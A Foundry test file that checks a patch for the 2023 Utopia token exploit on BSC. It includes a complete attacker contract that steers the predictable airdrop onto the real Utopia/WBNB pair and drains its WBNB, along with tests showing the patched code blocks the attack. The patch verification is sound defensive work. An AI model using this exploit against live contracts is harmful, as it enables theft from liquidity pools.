// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for Utopia (BSC, July 2023).
//
// The fix (patch/fix.diff): _airdrop() adds 1 wei to the derived address
// (`_balances[airdropAddress] += airdropAmount`), counts it in `_tTotal` and emits it as a
// mint, instead of overwriting `_balances[airdropAddress] = 1`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/Utopia.sol) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-07-Utopia_exp --match-path test/Utopia_patch.sol -vv

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function lastAirdropAddress() external view returns (address);
}

interface IPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function skim(address to) external;
    function sync() external;
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouter {
    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) external pure returns (uint256);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IToken constant WBNB = IToken(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IToken constant UTOPIA = IToken(0xb1da08C472567eb0EC19639b1822F578d39F3333);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPair constant PAIR = IPair(0xfeEf619a56fCE9D003E20BF61393D18f62B0b2D5); // token0 = Utopia, token1 = WBNB

/// The DeFiHackLabs attack from test/Utopia_exp.sol (testExploit / WBNBToUtopia /
/// UtopiaToWBNB), moved into its own contract so it can run against both versions.
contract UtopiaAttacker {
    function run() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        UTOPIA.approve(address(ROUTER), type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(UTOPIA);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB.balanceOf(address(this)), 0, path, address(this), block.timestamp + 1000
        );
        UTOPIA.transfer(address(PAIR), 1);

        uint256 seed = (uint160(UTOPIA.lastAirdropAddress()) | uint160(block.number)) ^ uint160(address(PAIR))
            ^ uint160(address(PAIR));
        address notRandomAirdropAddr = address(uint160(seed | 1));

        PAIR.skim(notRandomAirdropAddr);
        PAIR.sync();
        UTOPIA.transfer(address(PAIR), 1);
        PAIR.sync();

        (uint256 reserveUtopia, uint256 reserveWBNB,) = PAIR.getReserves();
        uint256 amountOut = ROUTER.getAmountOut(32, reserveUtopia, reserveWBNB);
        UTOPIA.transfer(address(PAIR), 32);
        PAIR.swap(0, amountOut, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {}
}

contract UtopiaPatchTest is Test {
    uint256 constant SEED = 0.01 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xb1da08c472567eb0ec19639b1822f578d39f3333.hex";
    bytes32 constant SALT = keccak256("Utopia_patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 30_119_396);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(UTOPIA), "Utopia");
        vm.label(address(ROUTER), "Router");
        vm.label(address(PAIR), "Utopia/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(address(UTOPIA), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (UtopiaAttacker attacker) {
        attacker = new UtopiaAttacker{salt: SALT}();
        deal(address(WBNB), address(attacker), SEED);
        attacker.run();
    }

    /// Control: on the original code the pair's Utopia reserve is crushed and its WBNB drained.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        UtopiaAttacker attacker = _attack();
        uint256 got = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB after (seed 0.01)", got, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        assertGt(got, 400 ether, "vulnerable Utopia should let the attacker drain the pool");
        assertLt(WBNB.balanceOf(address(PAIR)), 20 ether, "pool WBNB drained");
    }

    /// The patched token: the same attack only donates 1 wei to the pair, so the pool keeps
    /// its Utopia reserve and its WBNB, and the attacker ends with less than it started with.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        (uint256 utopiaReserveBefore,,) = PAIR.getReserves();
        UtopiaAttacker attacker = _attack();
        uint256 got = WBNB.balanceOf(address(attacker));
        (uint256 utopiaReserveAfter, uint256 wbnbReserveAfter,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: attacker WBNB after (seed 0.01)", got, 18);
        emit log_named_decimal_uint("patched: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pair Utopia reserve before", utopiaReserveBefore, 18);
        emit log_named_decimal_uint("patched: pair Utopia reserve after", utopiaReserveAfter, 18);
        assertLt(got, SEED, "attacker must not profit");
        assertGe(WBNB.balanceOf(address(PAIR)), pairWbnbBefore, "pool WBNB must not be drained");
        assertGe(wbnbReserveAfter, pairWbnbBefore, "WBNB reserve intact");
        assertGt(utopiaReserveAfter, (utopiaReserveBefore * 99) / 100, "Utopia reserve not crushed");
    }

    /// The airdrop still runs on taxed pair transfers and can still be steered onto the pair,
    /// but it adds 1 wei to the pair's balance instead of wiping it, and totalSupply grows by
    /// exactly that wei.
    function test_patched_airdropAddsToExistingBalance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(UTOPIA), alice, 10 ether);
        PAIR.sync(); // reserve == balance
        (uint256 utopiaReserve,,) = PAIR.getReserves();
        vm.prank(alice);
        UTOPIA.transfer(address(PAIR), 1); // 1 wei of excess for skim (also runs one airdrop)

        uint256 supplyBefore = UTOPIA.totalSupply();
        address target = address(uint160((uint160(UTOPIA.lastAirdropAddress()) | uint160(block.number)) | 1));
        PAIR.skim(target); // skim's 1-wei transfer makes _airdrop() derive the pair itself

        assertEq(UTOPIA.lastAirdropAddress(), address(PAIR), "airdrop was steered onto the pair");
        // reserve + 1 (alice) + 1 (airdrop) - 1 (skimmed); the original code leaves 1 - 1 = 0
        assertEq(UTOPIA.balanceOf(address(PAIR)), utopiaReserve + 1, "pair keeps its reserve and gains 1 wei");
        assertEq(UTOPIA.totalSupply(), supplyBefore + 1, "the airdropped wei is counted in totalSupply");
    }

    /// Honest flows still work on the patched token: a router buy delivers Utopia, and a
    /// wallet-to-wallet transfer moves the exact amount.
    function test_patched_buyAndTransferStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(WBNB), alice, 1 ether);

        vm.startPrank(alice);
        WBNB.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(UTOPIA);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, alice, block.timestamp);
        uint256 bought = UTOPIA.balanceOf(alice);
        emit log_named_decimal_uint("patched: Utopia bought for 1 WBNB", bought, 18);
        assertGt(bought, 1 ether, "the buy delivers Utopia");

        UTOPIA.transfer(bob, 1 ether);
        vm.stopPrank();
        assertEq(UTOPIA.balanceOf(alice), bought - 1 ether, "alice debited");
        assertEq(UTOPIA.balanceOf(bob), 1 ether, "bob credited (no fee on wallet transfers)");
    }
}
